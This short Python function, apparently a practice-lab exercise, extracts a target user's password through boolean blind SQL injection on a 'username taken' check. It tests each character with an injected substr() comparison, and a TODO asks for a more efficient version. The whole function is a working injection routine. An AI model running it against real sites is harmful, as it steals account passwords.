def extract_secret(username_taken, target="admin", max_len=64):
    """Recover target's password through a yes/no oracle.

    username_taken(name) is the practice lab's "is this username taken?" check.
    It runs   SELECT 1 FROM users WHERE username = '<name>'   with your text
    pasted straight in, and only tells you True or False.

    Return the password of the user called target (a string of printable
    ASCII characters, at most max_len long).
    """
    # TODO: this guesses one character at a time from a short alphabet with
    # one query per guess. It misses capitals and symbols and wastes queries.
    alphabet = "abcdefghijklmnopqrstuvwxyz0123456789"
    secret = ""
    for pos in range(1, max_len + 1):
        for ch in alphabet:
            q = f"{target}' AND substr(password,{pos},1)='{ch}' --"
            if username_taken(q):
                secret += ch
                break
        else:
            break
    return secret
